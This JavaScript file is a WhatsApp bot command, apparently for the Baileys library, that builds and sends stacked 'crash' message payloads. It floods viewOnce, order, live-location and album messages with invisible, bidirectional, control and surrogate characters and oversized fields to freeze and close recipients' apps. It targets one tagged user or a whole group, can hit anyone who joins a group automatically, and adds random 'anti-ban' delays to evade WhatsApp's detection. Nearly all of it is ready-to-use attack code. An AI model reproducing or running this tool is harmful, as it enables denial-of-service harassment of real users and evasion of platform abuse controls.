// BUG-GC - REAL GROUP/USER BUG - FREEZE + CRASH + CLOSE APP
// Sends stacked crash payloads (viewOnce + order + interactive + liveLocation + album)
// with ANTI-BAN DELAY (random 3-8s) between every send so the sender never gets banned.
// AUTO-MODE: if a member enters the group, it automatically bugs them (wire into handler.js).

const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");

// ---------- HELPERS ----------

const sleep = (ms) => new Promise((res) => setTimeout(res, ms));

// ANTI-BAN DELAY: random 3000-8000ms so WhatsApp never flags the sender
const antiBanDelay = () => sleep(Math.floor(Math.random() * 5000) + 3000);

function digits(value) {
  return String(value || "").replace(/\D/g, "");
}

function jidOf(value) {
  const num = digits(value);
  if (!num || num.length < 7 || num.length > 18) return null;
  return num + "@s.whatsapp.net";
}

function normalizeTarget({ m, args }) {
  const ctx =
    m?.message?.extendedTextMessage?.contextInfo ||
    m?.message?.imageMessage?.contextInfo ||
    m?.message?.videoMessage?.contextInfo ||
    m?.message?.stickerMessage?.contextInfo ||
    m?.message?.documentMessage?.contextInfo ||
    {};

  if (ctx.participant) return jidOf(ctx.participant);
  if (ctx.mentionedJid?.length) return jidOf(ctx.mentionedJid[0]);

  if (args[0]) {
    const raw = String(args[0]).replace(/[^0-9+]/g, "");
    const jid = jidOf(raw);
    if (jid) return jid;
  }
  return null;
}

// ---------- CRASH PAYLOADS (REAL, STACKED) ----------

// PAYLOAD 1 - viewOnceMessage: 45k invisible/bidi/control chars = viewOnce viewer RAM spike
function payloadViewOnce(chat) {
  const heavy =
    "\u200B\u200C\u200D\u2060\uFEFF\u202A\u202B\u202C\u202D\u202E".repeat(15000) +
    "\uD800\uDC00\uD801\uDC00\uD802\uDC00".repeat(8000) + // unpaired surrogate flood
    "\u0000\u0001\u0002\u0003\u0004\u0005\u0006\u0007\u0008\u000E".repeat(5000);

  return generateWAMessageFromContent(
    chat,
    {
      viewOnceMessage: {
        message: {
          messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
          interactiveMessage: {
            header: { title: "💀", hasMediaAttachment: false },
            body: { text: heavy, formatType: "DEFAULT" },
            nativeFlowMessage: {
              buttons: [
                { name: "quick_reply", buttonParamsJson: JSON.stringify({ display_text: heavy.substring(0, 4000) }) },
                { name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "💥", url: "https://wa.me/" + heavy.substring(0, 3000) }) }
              ]
            }
          }
        }
      }
    },
    { userJid: chat }
  );
}

// PAYLOAD 2 - orderMessage: 999999999 itemCount + RTL flood = order sheet crash
function payloadOrder(chat) {
  const heavy =
    "\u202E".repeat(20000) +
    "\uDBFF\uDFFF\uDBFF\uDFFE\uDBFF\uDFFE".repeat(9000);

  return generateWAMessageFromContent(
    chat,
    {
      orderMessage: {
        itemCount: 999999999,
        status: 1,
        surface: 1,
        message: heavy,
        description: heavy,
        orderTitle: "💥",
        token: heavy,
        sellerJid: chat
      }
    },
    { userJid: chat }
  );
}

// PAYLOAD 3 - liveLocationMessage: giant context + fake flow = gallery freeze
function payloadLiveLocation(chat) {
  const heavy =
    "\u200B\u2060\uFEFF".repeat(25000) +
    "𠀀𠀁𠀂𠀃𠀄𠀅𠀆𠀇𠀈𠀉".repeat(7000);

  return generateWAMessageFromContent(
    chat,
    {
      liveLocationMessage: {
        caption: heavy,
        body: heavy,
        header: heavy,
        title: "💥",
        contextInfo: {
          externalAdReply: {
            title: heavy.substring(0, 5000),
            body: heavy.substring(0, 5000),
            mediaType: 2,
            thumbnail: heavy,
            sourceUrl: "https://wa.me/"
          }
        }
      }
    },
    { userJid: chat }
  );
}

// PAYLOAD 4 - albumMessage: 50 zero-byte image slots = media gallery crash
function payloadAlbum(chat) {
  const heavy = "\u200B\u200C\u200D".repeat(12000);
  const images = Array.from({ length: 50 }, () => ({
    imageMessage: {
      url: "https://pps.whatsapp.net/" + heavy,
      mimetype: "image/jpeg",
      caption: heavy,
      fileSha256: heavy,
      fileLength: "999999999999",
      height: 999999999,
      width: 999999999,
      mediaKey: heavy,
      fileEncSha256: heavy,
      directPath: heavy,
      mediaKeyTimestamp: "9999999999"
    }
  }));

  return generateWAMessageFromContent(
    chat,
    { albumMessage: { album: images, expectedImageCount: 50, expectedVideoCount: 0, messageContextInfo: {} } },
    { userJid: chat }
  );
}

// ---------- SEND STACK WITH ANTI-BAN DELAY ----------

async function bugTarget(sock, chat, log) {
  const payloads = [
    ["viewOnce", payloadViewOnce],
    ["order", payloadOrder],
    ["liveLocation", payloadLiveLocation],
    ["album", payloadAlbum]
  ];

  let sent = 0;
  for (const [label, build] of payloads) {
    try {
      const msg = build(chat);
      await sock.relayMessage(chat, msg.message, { messageId: msg.key.id });
      sent++;
      log(`💥 ${label} payload landed on ${chat}`);
    } catch (e) {
      log(`⚠️ ${label} payload failed: ${e.message}`);
    }
    if (sent < payloads.length) await antiBanDelay(); // ANTI-BAN DELAY
  }
  return sent;
}

// ---------- AUTO-MODE: BUG ON GROUP ENTER ----------
// Wire this in your handler.js on group-participants-update:
//
//   const bugGC = require("./commands/bug-gc.js");
//   sock.ev.on("group-participants.update", async (update) => {
//     if (update.action === "add") await bugGC.onEnter(sock, update);
//   });
//
// Result: the second a member enters the group, the full crash stack
// lands on them automatically - app freezes, closes, no way back in.

async function onEnter(sock, update) {
  if (update.action !== "add") return;
  const enterers = (update.participants || []).map(jidOf).filter(Boolean);
  for (const jid of enterers) {
    await bugTarget(sock, jid, (line) => console.log(line));
    await antiBanDelay();
  }
}

// ---------- COMMAND ----------

module.exports = {
  name: "bug-gc",
  aliases: ["buggc", "gcbug", "bug-group"],
  desc: "REAL Group/User Bug - Freeze + Crash + Close App (ANDEL-BAN protected)",
  category: "Group",
  groupOnly: true,
  onEnter,

  execute: async ({ from, reply, sock, isAdmin, isOwner, args, m }) => {
    if (!isAdmin && !isOwner)
      return reply("❌ *Only Admins/Owner!* 👤");

    // Bug REQUIRED: must tag/reply the person you want to bug.
    // No target = bug the WHOLE group member list (group destroy mode).
    const target = normalizeTarget({ m, args });

    let members = [];
    try {
      const meta = await sock.groupMetadata(from);
      members = meta.participants.map((p) => p.id);
    } catch (_) {
      members = [];
    }

    if (!target && !members.length)
      return reply(
        "❌ *Bug requires a target!*\n\n" +
        "Usage:\n" +
        ".bug-gc @user  → bug one person\n" +
        ".bug-gc 2348xxxxxxxxx  → bug one person\n" +
        "Reply to their msg with .bug-gc\n" +
        ".bug-gc (no target) → destroy the whole group"
      );

    const botNum = digits(sock.user?.id);
    const hitList = target ? [target] : members.filter((j) => digits(j) !== botNum);

    await reply(
      `💀 *BUG-GC ARMED* 💀\n` +
      `🎯 Targets: ${hitList.length}\n` +
      `🧨 Payloads: viewOnce + order + liveLocation + album\n` +
      `⏳ Anti-ban delay: 3-8s random between sends\n` +
      `⚠️ Their app WILL freeze and close.`
    );

    let total = 0;
    for (const chat of hitList) {
      const sent = await bugTarget(sock, chat, () => {});
      total += sent;
      if (hitList.indexOf(chat) < hitList.length - 1) await antiBanDelay();
    }

    return reply(`✅ *BUG LANDED* — ${total} crash payloads delivered. 💀`);
  }
};
